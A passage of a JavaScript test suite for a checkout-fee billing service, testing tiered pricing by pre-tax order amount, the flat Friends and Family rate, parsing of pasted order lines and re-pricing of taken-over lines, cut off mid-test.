      const vic = await billOf(vicKey);
      assert.deepEqual([vic.exempt, vic.family, vic.prices.checkout, vic.prices.family, vic.block], [null, true, 500, 500, null], v);
      assert.ok(vic.lines.some((l) => l.orderNo === "VF-A1"), "their invoice shows");
      assert.deepEqual(await billOf(umaKey).then((x) => [x.prices.checkout, x.prices.family]), [750, 500]);
      assert.equal((await billOf(ginaKey)).exempt, null, "never exempt as Friends and Family");
      assert.equal(doneOf((await billPost(offLink, { action: "add", key: vicHash, b: vb, store: "target", order: "VF-ADD-" + v, date: today })).location), `Added Target #VF-ADD-${v} to their invoice.`);
      assert.deepEqual(vicLines("VF-ADD-" + v), [500]);
      assert.deepEqual(["VF-ROW-" + v, "VF-ADD-" + v].map((no) => basisRows(no, vicHash)), [[{ basis: 5379, basis_from: "family", total: "" }], [{ basis: 0, basis_from: "family", total: "" }]], v);
      assert.deepEqual(priced(await billOf(vicKey), "VF-ADD-" + v), [500, null, "family"], v);
      html = unescape(await (await fetchOnce(offLink)).text());
      assert.ok(html.includes("Friends and Family pay $5 per checkout, due the same way.") && /<td>Friends and Family · \$5 per checkout<\/td>/.test(html), v);
      assert.ok(!/<td>Friends and Family[^<]*<\/td>\s*<td class="st">Not charged<\/td>/.test(html), `${v}: none of them "Not charged"`);
      assert.ok(unescape(await (await fetchOnce(`${offLink}&b=${vb}`)).text()).includes("Friends and Family always pay $5 per checkout, whatever the order's amount, with no plan to pick;"), v);
      assert.equal((await (await adminGet("/admin/billing")).json()).prices.family, 500);
    }
    sqlRun("DELETE FROM billing_config WHERE k = 'price:family'");
    assert.equal(webhookPosts.length, before, "and nothing posted");
    assert.equal((await billOf(bobKey)).exempt, "owner");
  });
  // The price by the order's amount before tax (2026-11-16, the owner: "Friends and family are always $5. Orders that is
  // before $1-49.99, $5. 50-99.99, $10. $100-149.99, $15. 150-199.99, $20. Anything over 200 is $25. All prices are included
  // before tax."), then on 2026-11-20: "Under $50: $5, $50 to $99.99: $10, $100 and over: $15". The box's price is $7.50 here
  // (above), so a line at it is one whose amount wasn't known.
  await test("the price by the order's amount before tax: an order alert's `sub` takes its tier at each boundary (over its total), and isn't kept with the alert", async () => {
    const cases = [["UT-50C", "0.50", 500, 50], ["UT-4999", "49.99", 500, 4999], ["UT-5000", "$50.00", 1000, 5000], ["UT-9999", "99.99", 1000, 9999], ["UT-10000", "100", 1500, 10000],
      ["UT-14999", "149.99", 1500, 14999], ["UT-15000", "$150", 1500, 15000], ["UT-19999", "$199.99", 1500, 19999], ["UT-20000", "200.00", 1500, 20000], ["UT-BIG", "$1,234.56", 1500, 123456],
      ["UT-MAX", "$100,000.00", 1500, 10000000]];
    const t0 = Date.now() - 1;
    const r = await alerts(cases.map(([no, sub]) => billEv({ account: umaAcct, orderNo: no, sub, total: "$500.00" })));
    assert.equal(r.sent, cases.length, "every alert reaches the buyer");
    const st = await billOf(umaKey);
    for (const [no, , amount, basis] of cases) {
      assert.deepEqual(priced(st, no), [amount, basis, "sub"], no);
      assert.deepEqual(basisRows(no), [{ basis, basis_from: "sub", total: "" }], no);
    }
    assert.ok(!dbRows("SELECT name FROM pragma_table_info('alerts')").some((c) => c.name === "sub"), "no column for it");
    const got = await (await api(`/alerts?since=${t0}`, umaKey)).json(), a = got.alerts.find((x) => x.orderNo === "UT-4999");
    assert.deepEqual([a.total, "sub" in a], ["$500.00", false], "the alert keeps its total, never the amount before tax");
  });
  await test("the price by the order's amount before tax: with only its total (with tax), the most US sales tax can be (11.5%) comes off first; with neither, it's the price when the amount isn't known; a `sub` that isn't an amount counts as none", async () => {
    await alerts([billEv({ account: umaAcct, orderNo: "UT-T6418", total: "$64.18" }), billEv({ account: umaAcct, orderNo: "UT-T5500", total: "$55.00" }),
      billEv({ account: umaAcct, orderNo: "UT-T1115", total: "1,115.00" }), billNo({ account: umaAcct, orderNo: "UT-NONE" }),
      billEv({ account: umaAcct, orderNo: "UT-BADSUB", sub: "12.345", total: "$64.18" }), billNo({ account: umaAcct, orderNo: "UT-BADBOTH", sub: "abc", total: "about $60" })]);
    const st = await billOf(umaKey);
    assert.deepEqual(priced(st, "UT-T6418"), [1000, 5756, "total"], "$64.18 / 1.115 = $57.56: $10");
    assert.deepEqual(priced(st, "UT-T5500"), [500, 4933, "total"], "$55.00 / 1.115 = $49.33: $5, tax never pushing it up a tier");
    assert.deepEqual(priced(st, "UT-T1115"), [1500, 100000, "total"]);
    assert.deepEqual(basisRows("UT-T6418"), [{ basis: 5756, basis_from: "total", total: "$64.18" }], "the total it came from, as written here");
    assert.deepEqual(basisRows("UT-T1115"), [{ basis: 100000, basis_from: "total", total: "$1,115.00" }]);
    assert.deepEqual(priced(st, "UT-NONE"), [750, null, null], "the box's price");
    assert.deepEqual(basisRows("UT-NONE"), [], "no basis row for a line priced without an amount");
    assert.deepEqual(priced(st, "UT-BADSUB"), [1000, 5756, "total"], "a sub with a third decimal: the total then");
    assert.deepEqual(priced(st, "UT-BADBOTH"), [750, null, null]);
  });
  await test("the price by the order's amount before tax: an order sent again keeps the amount and basis it was written with, and writes no second basis row", async () => {
    const before = await lineOf(umaKey, "UT-4999"), orphans = () => dbRows("SELECT COUNT(*) AS n FROM billing_line_basis WHERE line_id NOT IN (SELECT id FROM billing_lines)")[0].n, o0 = orphans();
    await alerts([billEv({ account: umaAcct, orderNo: "UT-4999", sub: "150.00", stage: "shipped" }), billEv({ account: umaAcct, orderNo: "UT-4999", sub: "150.00" }),
      billNo({ account: umaAcct, orderNo: "UT-NONE", sub: "120.00" })]);
    const st = await billOf(umaKey), l = st.lines.find((x) => x.orderNo === "UT-4999");
    assert.deepEqual([l.id, l.amount, l.basis, l.basisFrom], [before.id, 500, 4999, "sub"]);
    assert.deepEqual(basisRows("UT-4999"), [{ basis: 4999, basis_from: "sub", total: "" }]);
    assert.deepEqual([priced(st, "UT-NONE"), basisRows("UT-NONE")], [[750, null, null], []], "one priced without an amount stays so");
    assert.equal(orphans(), o0, "a basis row only for a line that went in");
  });
  await test("the price by the order's amount before tax: a buyer's FAFO reports `sub` or `total`; the parser takes only plain dollar amounts (\"12.345\", \"abc\", \"-5\", \"$0.00\" and \"1e5\" are none)", async () => {
    const order = (o) => ({ account: "both.own@example.com", store: "target", at: today, stage: "placed", ...o });
    const r = await (await api("/billing/checkouts", umaKey, { orders: [order({ orderNo: "UR-SUB", sub: "120.00", total: "$133.80" }), order({ orderNo: "UR-TOTAL", total: "$230.00" }),
      order({ orderNo: "UR-NONE" }), ...["12.345", "abc", "-5", "$0.00", "1e5", "$100,000.01", "1,23"].map((sub, i) => order({ orderNo: "UR-BAD-" + i, sub }))] })).json();
    assert.deepEqual(r, { ok: true, added: 10, canceled: 0, ignored: 0 });
    const st = await billOf(umaKey);
    assert.deepEqual(priced(st, "UR-SUB"), [1500, 12000, "sub"]);
    assert.deepEqual(priced(st, "UR-TOTAL"), [1500, 20628, "total"], "$230.00 / 1.115 = $206.28");
    assert.deepEqual(priced(st, "UR-NONE"), [750, null, null], "a FAFO before 1.9.154 sends neither: the price when the amount isn't known");
    for (let i = 0; i < 7; i++) assert.deepEqual([priced(st, "UR-BAD-" + i), basisRows("UR-BAD-" + i)], [[750, null, null], []], "UR-BAD-" + i);
  });
  // An invoice row on the Billing page (a buyer's Details): its state, then its amount and what it was priced on.
  const rowNote = (view, no, state, amount, text) => assert.ok(new RegExp(`#${no}<br>[^\\n]*</td>\\s*<td><span[^>]*>${state}</span><br><span[^>]*>due [^<]+</span></td><td>${amount.replace(/[$.]/g, "\\$&")}<br><span style="font-size:12px">${text.replace(/[$.()]/g, "\\$&")}</span></td>`).test(view), `${no}: ${amount} ${text}`);
  await test("the price by the order's amount before tax: Friends and Family pay $5 whatever the amount (its basis is kept, for the page, as theirs: basisFrom \"family\")", async () => {
    await alerts([billEv({ account: vicAcct(), orderNo: "VT-SUB", sub: "250.00" }), billEv({ account: vicAcct(), orderNo: "VT-TOTAL", total: "$180.00" })]);
    assert.equal((await (await api("/billing/checkouts", vicKey, { orders: [{ account: "vic.own@example.com", store: "target", orderNo: "VT-OWN", at: today, stage: "placed", sub: "199.99" }] })).json()).added, 1);
    const vicHash = hashOf(vicKey), vb = vicHash.slice(0, 16);
    assert.equal(doneOf((await billPost(offLink, { action: "add", key: vicHash, b: vb, store: "target", order: "VT-ADD", date: today, amount: "500" })).location), "Added Target #VT-ADD to their invoice.");
    const vic = await billOf(vicKey);
    assert.deepEqual(["VT-SUB", "VT-TOTAL", "VT-OWN", "VT-ADD"].map((no) => priced(vic, no)), [[500, 25000, "family"], [500, 16143, "family"], [500, 19999, "family"], [500, 50000, "family"]]);
    assert.deepEqual(basisRows("VT-TOTAL", vicHash), [{ basis: 16143, basis_from: "family", total: "" }], "the amount, for information; no total (it isn't what it's priced on)");
    assert.equal(vic.lines.find((x) => x.orderNo === "VT-TOTAL").basisTotal, null);
    assert.deepEqual([vic.prices.checkout, vic.prices.family, vic.prices.unknown, vic.prices.tiers], [500, 500, 750, TIERS], "the tiers still go, for the page to show they're not theirs");
    rowNote(unescape(await (await fetchOnce(`${offLink}&b=${vb}`)).text()), "VT-SUB", "Due", "$5", "Friends and Family price");
  });
  await test("Friends and Family's lines stay theirs once the owner charges them: GET /billing's basisFrom \"family\" (no basisTotal) and the Billing page's \"Friends and Family price\", never the tier of the amount kept with them; a checkout from after Charge takes its tier", async () => {
    const vicHash = hashOf(vicKey), vb = vicHash.slice(0, 16), after = new Date(Date.now() + 2 * DAY).toISOString().slice(0, 10);
    assert.equal(doneOf((await billPost(offLink, { action: "charge", key: vicHash, b: vb })).location),
      `They're charged now, like any buyer approved after payments began: ${TIER_WORDS} ($7.50 when FAFO can't tell an order's amount), for checkouts from now on.`);
    try {
      await alerts([billEv({ account: vicAcct(), orderNo: "VT-CHG", at: after, sub: "250.00" })]);
      const st = await billOf(vicKey), line = (no) => st.lines.find((x) => x.orderNo === no);
      assert.deepEqual([st.family, st.prices.checkout], [false, 750], "charged now");
      assert.deepEqual(["VT-SUB", "VT-TOTAL", "VT-OWN", "VT-ADD"].map((no) => [line(no).amount, line(no).basis, line(no).basisFrom, line(no).basisTotal]),
        [[500, 25000, "family", null], [500, 16143, "family", null], [500, 19999, "family", null], [500, 50000, "family", null]], "their $5 lines from before, as Friends and Family's");
      assert.deepEqual(["VF-A1", "VF-A2", "VF-A3", "VF-PASTE-4", "VF-ADD-0"].map((no) => [line(no).amount, line(no).basis, line(no).basisFrom, line(no).basisTotal]),
        [[500, 5379, "family", null], ...Array(4).fill([500, null, "family", null])], "and those whose amount wasn't known (their FAFO's report, Add, Paste): Friends and Family's, not \"amount not known\"");
      assert.deepEqual(priced(st, "VT-CHG"), [1500, 25000, "sub"], "one from after Charge: $15, its tier");
      const view = unescape(await (await fetchOnce(`${offLink}&b=${vb}`)).text());
      rowNote(view, "VT-SUB", "Due", "$5", "Friends and Family price");
      rowNote(view, "VT-ADD", "Due", "$5", "Friends and Family price");
      for (const no of ["VF-A1", "VF-A2", "VF-A3", "VF-PASTE-4", "VF-ADD-0"]) rowNote(view, no, "Due", "$5", "Friends and Family price");
      rowNote(view, "VT-CHG", "Due", "$15", "on $250.00 before tax");
    } finally {
      await billPost(offLink, { action: "family", key: vicHash, b: vb });
      sqlRun("DELETE FROM billing_line_basis WHERE line_id IN (SELECT id FROM billing_lines WHERE order_no = 'VT-CHG')");
      sqlRun("DELETE FROM billing_lines WHERE order_no = 'VT-CHG'");
    }
    assert.equal((await billOf(vicKey)).family, true, "Friends and Family again");
  });
  await test("Billing page: Add a checkout takes the order's amount before tax (optional; anything but a dollar amount adds nothing), and each invoice row says what it was priced on", async () => {
    const ub = umaHash.slice(0, 16), add = (order, amount) => billPost(offLink, { action: "add", key: umaHash, b: ub, store: "target", order, date: today, ...(amount === undefined ? {} : { amount }) });
    const view0 = unescape(await (await fetchOnce(`${offLink}&b=${ub}`)).text());
    assert.ok(view0.includes(`<label>Order amount before tax<input name="amount" inputmode="decimal" maxlength="20" autocomplete="off" spellcheck="false" placeholder="Leave empty if you don't know it"></label>
        <p class="hint">Priced by its tier: ${TIER_LIST}. Left empty, it's $7.50, the price when the amount isn't known. Friends and Family always pay $5.</p>`), view0.slice(-4000));
    assert.ok(!/<p class="hint">[^<]*by the order's amount before tax/.test(view0.slice(view0.indexOf("Order amount before tax"))), "the label says it already: not again in the hint under it");
    assert.equal(doneOf((await add("OWN-AMT-1", "120.00")).location), "Added Target #OWN-AMT-1 to their invoice.");
    assert.equal(doneOf((await add("OWN-AMT-2", "")).location), "Added Target #OWN-AMT-2 to their invoice.");
    assert.equal(doneOf((await add("OWN-AMT-3")).location), "Added Target #OWN-AMT-3 to their invoice.", "a page from before, with no box for it");
    assert.equal(doneOf((await add("OWN-AMT-4", " $1,234.56 ")).location), "Added Target #OWN-AMT-4 to their invoice.");
    for (const bad of ["12.345", "abc", "-5", "$0.00", "1e5", "50 dollars"]) {
      const r = await add("OWN-AMT-BAD", bad);
      assert.deepEqual([doneOf(r.location), errOf(r.location)], [null, "Not added: type the order's amount before tax in dollars, like 59.98, or leave it empty."], bad);
    }
    assert.equal(await lineOf(umaKey, "OWN-AMT-BAD"), undefined, "nothing added");
    const st = await billOf(umaKey);
    assert.deepEqual(["OWN-AMT-1", "OWN-AMT-2", "OWN-AMT-3", "OWN-AMT-4"].map((no) => priced(st, no)), [[1500, 12000, "owner"], [750, null, null], [750, null, null], [1500, 123456, "owner"]]);
    const view = unescape(await (await fetchOnce(`${offLink}&b=${ub}`)).text());
    const note = (no, amount, text) => assert.ok(new RegExp(`#${no}<br>[^\\n]*</td>\\s*<td><span[^>]*>Due</span><br><span[^>]*>due [^<]+</span></td><td>${amount.replace(/[$.]/g, "\\$&")}<br><span style="font-size:12px">${text.replace(/[$.()]/g, "\\$&")}</span></td>`).test(view), `${no}: ${text}`);
    note("OWN-AMT-1", "$15", "on $120.00 before tax");
    note("OWN-AMT-2", "$7.50", "amount not known");
    note("UT-4999", "$5", "on $49.99 before tax");
    note("UT-T6418", "$10", "on about $57.56 before tax (from the $64.18 total)");
    note("UT-MAX", "$15", "on $100,000.00 before tax");
    note("UR-NONE", "$7.50", "amount not known");
    // The date and when it's due stay on one line each, beside the amount's note (the second review: "2026-11-" over "16").
    assert.ok(view.includes(`<tr><td style="white-space:nowrap">${today}</td><td class="em">Target #OWN-AMT-1<br>`), "the date doesn't wrap");
    assert.ok(new RegExp(`#OWN-AMT-1<br>[^\\n]*</td>\\s*<td><span[^>]*>Due</span><br><span style="font-size:12px;white-space:nowrap">due [^<]+</span></td>`).test(view), "nor its due date");
    const invoice = view.slice(view.indexOf("<h3>Their invoice</h3>"), view.indexOf("<h3>Add a checkout</h3>"));
    assert.ok(invoice.includes("<tbody>") && !/<tr><td>\d{4}-\d{2}-\d{2}<\/td>/.test(invoice), "on any row of the invoice");
  });
  await test("Billing page: a pasted line's first \"$\" amount (never inside its email) is the order's amount before tax, shown with the price it gives; the order number is found as before", async () => {
    const paste = [`✅ Success | Target | Order #PASTE-A1 | $59.98 | uma.one@example.com | ${today}`, `Success Target PASTE-A2 uma.one@example.com total $1,234.56, tax $10.00 ${today}`,
      `Success Target PASTE-A3 uma.one@example.com ${today}`, `Target PASTE-A4 uma$12.50@example.com ${today}`, `Target $99999 PASTE-A5 uma.one@example.com ${today}`,
      `Target 102003004006 $12.345 uma.one@example.com ${today}`, `Target VF-PASTE-9 vic.own@example.com $250.00 ${today}`].join("\n");
    const pv = await billPost(offLink, { action: "paste-preview", paste, store: "target", date: today });
    assert.equal(pv.status, 200);
    const row = (no, info, outcome) => assert.ok(new RegExp(`<span style="font-size:12px">${`Target · #${no} · ${today}${info ? " · " + info : ""}`.replace(/[$.]/g, "\\$&")}</span></td>(?:(?!</tr>)[\\s\\S])*?<td( style="color:#5fd39a")?>${outcome.replace(/[$.()]/g, "\\$&")}</td></tr>`).test(pv.text), `${no}: ${outcome}\n${pv.text.slice(-5000)}`);
    row("PASTE-A1", "$59.98", "Will add · $10 · on $59.98 before tax");
    row("PASTE-A2", "$1,234.56", "Will add · $15 · on $1,234.56 before tax");
    row("PASTE-A3", "", "Will add · $7.50 · amount not known");
    row("PASTE-A4", "", "No slot out with this email on that date");
    row("PASTE-A5", "$99,999.00", "Will add · $15 · on $99,999.00 before tax");
    row("102003004006", "", "Will add · $7.50 · amount not known");
    row("VF-PASTE-9", "$250.00", "Will add · $5 (Friends and Family) · on $250.00 before tax");
    assert.ok(pv.text.includes(">Add 6 checkouts<"));
    const add = await billPost(offLink, { action: "paste-add", paste, store: "target", date: today });
    assert.deepEqual([doneOf(add.location), errOf(add.location)], ["Added 6 checkouts.", "1 line weren't added (preview them to see why)."]);
    const st = await billOf(umaKey);
    assert.deepEqual(["PASTE-A1", "PASTE-A2", "PASTE-A3", "PASTE-A5", "102003004006"].map((no) => priced(st, no)),
      [[1000, 5998, "owner"], [1500, 123456, "owner"], [750, null, null], [1500, 9999900, "owner"], [750, null, null]]);
    assert.deepEqual(priced(await billOf(vicKey), "VF-PASTE-9"), [500, 25000, "family"], "Friends and Family's, with the amount read");
    const html = unescape(await (await fetchOnce(offLink)).text());
    assert.ok(html.includes("A dollar amount on a line (like $59.98) is taken as the order's amount before tax and prices it by its tier; without one, it's $7.50."), html.slice(-4000));
  });
  // A pasted line's row in Paste checkouts' check: what was read from it (store, order, date, its amount), then its outcome.
  const pasteRow = (html, no, info, outcome) => assert.ok(new RegExp(`<span style="font-size:12px">${`Target · #${no} · ${today}${info ? " · " + info : ""}`.replace(/[$.]/g, "\\$&")}</span></td>(?:(?!</tr>)[\\s\\S])*?<td( style="color:#5fd39a")?>${outcome.replace(/[$.()]/g, "\\$&")}</td></tr>`).test(html), `${no}: ${outcome}\n${html.slice(-5000)}`);
  await test("Billing page: a pasted \"$\" amount right after a minus sign or a dash, or in brackets, is a discount, never the order's amount (the next one counts); a spaced dash is a separator; one running into a letter or digit is no amount", async () => {
    const lines = [[`Target PASTE-D1 uma.one@example.com Discount -$5.00 | Total $64.18 ${today}`, "$64.18", "Will add · $10 · on $64.18 before tax"],
      [`Target PASTE-D2 uma.one@example.com Success - Target - $150.00 ${today}`, "$150.00", "Will add · $15 · on $150.00 before tax"],
      [`Target PASTE-D3 uma.one@example.com Credit –$20.00, −$3.50, then $45.10 ${today}`, "$45.10", "Will add · $5 · on $45.10 before tax"],
      [`Target PASTE-D4 uma.one@example.com Refund ($5.00) ${today}`, "", "Will add · $7.50 · amount not known"],
      [`Target PASTE-D5 uma.one@example.com ( $5.00) $210.00 ${today}`, "$210.00", "Will add · $15 · on $210.00 before tax"],
      [`Target PASTE-D6 uma.one@example.com $1e5 ${today}`, "", "Will add · $7.50 · amount not known"],
      [`Target PASTE-D7 uma.one@example.com $5.00USD ${today}`, "", "Will add · $7.50 · amount not known"],
      [`Target PASTE-D8 uma.one@example.com $1e5 then $120.00 ${today}`, "$120.00", "Will add · $15 · on $120.00 before tax"]];
    const paste = lines.map((l) => l[0]).join("\n");
    const pv = await billPost(offLink, { action: "paste-preview", paste, store: "target", date: today });
    assert.equal(pv.status, 200);
    const html = unescape(pv.text);
    lines.forEach(([, info, outcome], i) => pasteRow(html, "PASTE-D" + (i + 1), info, outcome));
    const add = await billPost(offLink, { action: "paste-add", paste, store: "target", date: today });
    assert.deepEqual([doneOf(add.location), errOf(add.location)], ["Added 8 checkouts.", null]);
    const st = await billOf(umaKey);
    assert.deepEqual(lines.map((l, i) => priced(st, "PASTE-D" + (i + 1))), [[1000, 6418, "owner"], [1500, 15000, "owner"], [500, 4510, "owner"], [750, null, null], [1500, 21000, "owner"],
      [750, null, null], [750, null, null], [1500, 12000, "owner"]]);
  });
  // A line their FAFO reported, taken over by an order alert or the owner (2026-11-16, the 1.9.154 review): one priced with no
  // amount (a FAFO before 1.9.154) and no Stripe page holding it takes the amount that comes with the take-over; one with an
  // amount of its own, or being paid, keeps its amount. Uma's FAFO reports these with no amount: $7.50, the box's price.
  const umaReport = async (orders) => (await api("/billing/checkouts", umaKey, { orders: orders.map((o) => ({ account: "uma.one@example.com", store: "target", at: today, stage: "placed", ...(typeof o === "string" ? { orderNo: o } : o) })) })).json();
  const takeOf = (st, no) => { const l = st.lines.find((x) => x.orderNo === no); return [l.amount, l.basis, l.basisFrom, l.basisTotal, l.source]; };
  // The basis rows on a line, by its id: the take-over's goes on the line that was there.
  const basisOn = (id) => dbRows(`SELECT basis, basis_from, total FROM billing_line_basis WHERE line_id = '${id}'`);
  await test("a line taken over re-prices their FAFO's report when it had no amount and no Stripe page holds it: by Paste, Add a checkout and an order alert (its sub, or its total), with the basis on that same line; the check and Add say so", async () => {
    const ub = umaHash.slice(0, 16), nos = ["UR-RP-P1", "UR-RP-N1", "UR-RP-A1", "UR-RP-B1", "UR-RP-S1", "UR-RP-T1"];
    const orphans = () => dbRows("SELECT COUNT(*) AS n FROM billing_line_basis WHERE line_id NOT IN (SELECT id FROM billing_lines)")[0].n, o0 = orphans();
    assert.equal((await umaReport(nos)).added, 6);
    const st0 = await billOf(umaKey), id = Object.fromEntries(nos.map((no) => [no, st0.lines.find((l) => l.orderNo === no).id]));
    for (const no of nos) assert.deepEqual(takeOf(st0, no), [750, null, null, null, "buyer"], no);
    // Paste: one with an amount, one without.
    const paste = [`Target UR-RP-P1 uma.one@example.com $180.00 ${today}`, `Target UR-RP-N1 uma.one@example.com ${today}`].join("\n");
    const pv = await billPost(offLink, { action: "paste-preview", paste, store: "target", date: today });
    const html = unescape(pv.text);
    pasteRow(html, "UR-RP-P1", "$180.00", "Will take over their FAFO's report · $15 · on $180.00 before tax");
    pasteRow(html, "UR-RP-N1", "", "Will take over their FAFO's report · keeps $7.50 · amount not known");
    assert.ok(html.includes(">Add 2 checkouts<"));
    assert.deepEqual(doneOf((await billPost(offLink, { action: "paste-add", paste, store: "target", date: today })).location), "Added 2 checkouts.");
    // Add a checkout: with an amount, and without (which keeps it).
    const add = (order, amount) => billPost(offLink, { action: "add", key: umaHash, b: ub, store: "target", order, date: today, ...(amount ? { amount } : {}) });
    assert.equal(doneOf((await add("UR-RP-A1", "180.00")).location), "Took over their FAFO's report of Target #UR-RP-A1 at $15 (on $180.00 before tax).");
    assert.equal(doneOf((await add("UR-RP-B1")).location), "Took over their FAFO's report of Target #UR-RP-B1, which keeps $7.50 (amount not known).");
    // Order alerts: by its sub, and by its total ($230.00 / 1.115 = $206.28).
    await alerts([billEv({ account: umaAcct, orderNo: "UR-RP-S1", sub: "180.00" }), billEv({ account: umaAcct, orderNo: "UR-RP-T1", total: "$230.00" })]);
    const st = await billOf(umaKey);
    assert.deepEqual(nos.map((no) => takeOf(st, no)), [[1500, 18000, "owner", null, "owner"], [750, null, null, null, "owner"], [1500, 18000, "owner", null, "owner"],
      [750, null, null, null, "owner"], [1500, 18000, "sub", null, "alert"], [1500, 20628, "total", "$230.00", "alert"]]);
    assert.deepEqual(nos.map((no) => st.lines.find((l) => l.orderNo === no).id), nos.map((no) => id[no]), "the same lines, taken over");
    assert.deepEqual(nos.map((no) => basisOn(id[no])), [[{ basis: 18000, basis_from: "owner", total: "" }], [], [{ basis: 18000, basis_from: "owner", total: "" }], [],
      [{ basis: 18000, basis_from: "sub", total: "" }], [{ basis: 20628, basis_from: "total", total: "$230.00" }]], "the basis on each line taken over with an amount, and only there");
    assert.equal(orphans(), o0, "none on a line that isn't there (the take-over's new id never went in)");
    const view = unescape(await (await fetchOnce(`${offLink}&b=${ub}`)).text());
    rowNote(view, "UR-RP-P1", "Due", "$15", "on $180.00 before tax");
    rowNote(view, "UR-RP-T1", "Due", "$15", "on about $206.28 before tax (from the $230.00 total)");
    rowNote(view, "UR-RP-N1", "Due", "$7.50", "amount not known");
  });
  await test("a line taken over keeps the amount and basis their FAFO's report was written with when it had an amount: by Add a checkout, Paste or an order alert, and the check and Add say the amount given isn't used", async () => {
    const ub = umaHash.slice(0, 16);
    const r = await (await api("/billing/checkouts", umaKey, { orders: [{ account: "both.own@example.com", store: "target", orderNo: "UR-TK-1", at: today, stage: "placed", sub: "30.00" },
      { account: "both.own@example.com", store: "target", orderNo: "UR-TK-2", at: today, stage: "placed", sub: "45.00" }] })).json();
    assert.equal(r.added, 2);
    assert.equal((await umaReport([{ orderNo: "UR-TK-3", sub: "30.00" }, { orderNo: "UR-TK-4", total: "$133.80" }])).added, 2);
    const id = Object.fromEntries((await billOf(umaKey)).lines.filter((l) => /^UR-TK-/.test(l.orderNo)).map((l) => [l.orderNo, l.id]));
    const paste = [`Target UR-TK-3 uma.one@example.com $180.00 ${today}`].join("\n");
    const pv = await billPost(offLink, { action: "paste-preview", paste, store: "target", date: today });
    pasteRow(unescape(pv.text), "UR-TK-3", "$180.00", "Will take over their FAFO's report · keeps $5 · on $30.00 before tax (the amount here isn't used)");
    assert.equal(doneOf((await billPost(offLink, { action: "paste-add", paste, store: "target", date: today })).location), "Added 1 checkout.");
    assert.equal(doneOf((await billPost(offLink, { action: "add", key: umaHash, b: ub, store: "target", order: "UR-TK-1", date: today, amount: "180.00" })).location),
      "Took over their FAFO's report of Target #UR-TK-1, which keeps $5 (on $30.00 before tax; the amount you typed isn't used).");
    assert.equal(doneOf((await billPost(offLink, { action: "add", key: umaHash, b: ub, store: "target", order: "UR-TK-4", date: today })).location),
      "Took over their FAFO's report of Target #UR-TK-4, which keeps $15 (on about $120.00 before tax, from the $133.80 total).");
    await alerts([billEv({ account: umaAcct, orderNo: "UR-TK-2", sub: "300.00" })]);
    const st = await billOf(umaKey);
    assert.deepEqual(["UR-TK-1", "UR-TK-2", "UR-TK-3", "UR-TK-4"].map((no) => takeOf(st, no)), [[500, 3000, "sub", null, "owner"], [500, 4500, "sub", null, "alert"],
      [500, 3000, "sub", null, "owner"], [1500, 12000, "total", "$133.80", "owner"]]);
    assert.deepEqual(["UR-TK-1", "UR-TK-2", "UR-TK-3", "UR-TK-4"].map((no) => basisOn(id[no])), [[{ basis: 3000, basis_from: "sub", total: "" }], [{ basis: 4500, basis_from: "sub", total: "" }],
      [{ basis: 3000, basis_from: "sub", total: "" }], [{ basis: 12000, basis_from: "total", total: "$133.80" }]], "the basis each had, on the same line, and no other");
  });
  await test("a line an open Stripe page holds keeps its amount when taken over, though it had none (the page charges what it was opened with): by Add a checkout, Paste or an order alert, with no basis written even when the amount given has that same price, and the check and Add say why; once that page is gone a take-over re-prices it", async () => {
    const ub = umaHash.slice(0, 16), nos = ["UR-PAY-A1", "UR-PAY-P1", "UR-PAY-S1", "UR-PAY-X1"], tens = ["UR-PAY-E1", "UR-PAY-E2", "UR-PAY-E3"];
    assert.equal((await umaReport(nos)).added, 4);
    // Three more at $10, the price when the amount isn't known then: the price $70.00's tier gives too (the second review).
    assert.equal(doneOf((await billPost(offLink, { action: "price", price: "10" })).location), "The price when the amount isn't known is $10 now, for checkouts from now on.");
    try { assert.equal((await umaReport(tens)).added, 3); }
    finally { assert.equal(doneOf((await billPost(offLink, { action: "price", price: "7.50" })).location), "The price when the amount isn't known is $7.50 now, for checkouts from now on."); }
    const p = await checkout(umaKey, { kind: "pay" });
    assert.equal(p.status, 200, JSON.stringify(p.body));
    const held = JSON.parse(dbRows(`SELECT line_ids FROM billing_payments WHERE id = '${p.body.pay}'`)[0].line_ids), st0 = await billOf(umaKey);
    const id = Object.fromEntries([...nos, ...tens].map((no) => [no, st0.lines.find((l) => l.orderNo === no).id]));
    assert.ok([...nos, ...tens].every((no) => held.includes(id[no])), "the page holds them");
    assert.deepEqual(tens.map((no) => takeOf(st0, no)), Array(3).fill([1000, null, null, null, "buyer"]));
    try {
      const paste = `Target UR-PAY-P1 uma.one@example.com $180.00 ${today}`;
      const pv = await billPost(offLink, { action: "paste-preview", paste, store: "target", date: today });
      pasteRow(unescape(pv.text), "UR-PAY-P1", "$180.00", "Will take over their FAFO's report · keeps $7.50 · amount not known (they're paying it now, so the amount here isn't used)");
      assert.equal(doneOf((await billPost(offLink, { action: "paste-add", paste, store: "target", date: today })).location), "Added 1 checkout.");
      assert.equal(doneOf((await billPost(offLink, { action: "add", key: umaHash, b: ub, store: "target", order: "UR-PAY-A1", date: today, amount: "180.00" })).location),
        "Took over their FAFO's report of Target #UR-PAY-A1, which keeps $7.50 (amount not known; they're paying it now, so the amount you typed isn't used).");
      await alerts([billEv({ account: umaAcct, orderNo: "UR-PAY-S1", sub: "180.00" })]);
      // $70.00, whose tier is $10, the amount the line keeps: still not priced on it, as the page charges what it holds.
      const paste10 = `Target UR-PAY-E2 uma.one@example.com $70.00 ${today}`;
      pasteRow(unescape((await billPost(offLink, { action: "paste-preview", paste: paste10, store: "target", date: today })).text), "UR-PAY-E2", "$70.00",
        "Will take over their FAFO's report · keeps $10 · amount not known (they're paying it now, so the amount here isn't used)");
      assert.equal(doneOf((await billPost(offLink, { action: "paste-add", paste: paste10, store: "target", date: today })).location), "Added 1 checkout.");
      assert.equal(doneOf((await billPost(offLink, { action: "add", key: umaHash, b: ub, store: "target", order: "UR-PAY-E1", date: today, amount: "70.00" })).location),
        "Took over their FAFO's report of Target #UR-PAY-E1, which keeps $10 (amount not known; they're paying it now, so the amount you typed isn't used).");
      await alerts([billEv({ account: umaAcct, orderNo: "UR-PAY-E3", sub: "70.00" })]);
      const st = await billOf(umaKey);
      assert.deepEqual(["UR-PAY-A1", "UR-PAY-P1", "UR-PAY-S1"].map((no) => takeOf(st, no)), [[750, null, null, null, "owner"], [750, null, null, null, "owner"], [750, null, null, null, "alert"]]);
      assert.deepEqual(tens.map((no) => takeOf(st, no)), [[1000, null, null, null, "owner"], [1000, null, null, null, "owner"], [1000, null, null, null, "alert"]]);
      assert.deepEqual([...nos.slice(0, 3), ...tens].map((no) => basisOn(id[no])), [[], [], [], [], [], []], "no basis written for a line it didn't price");
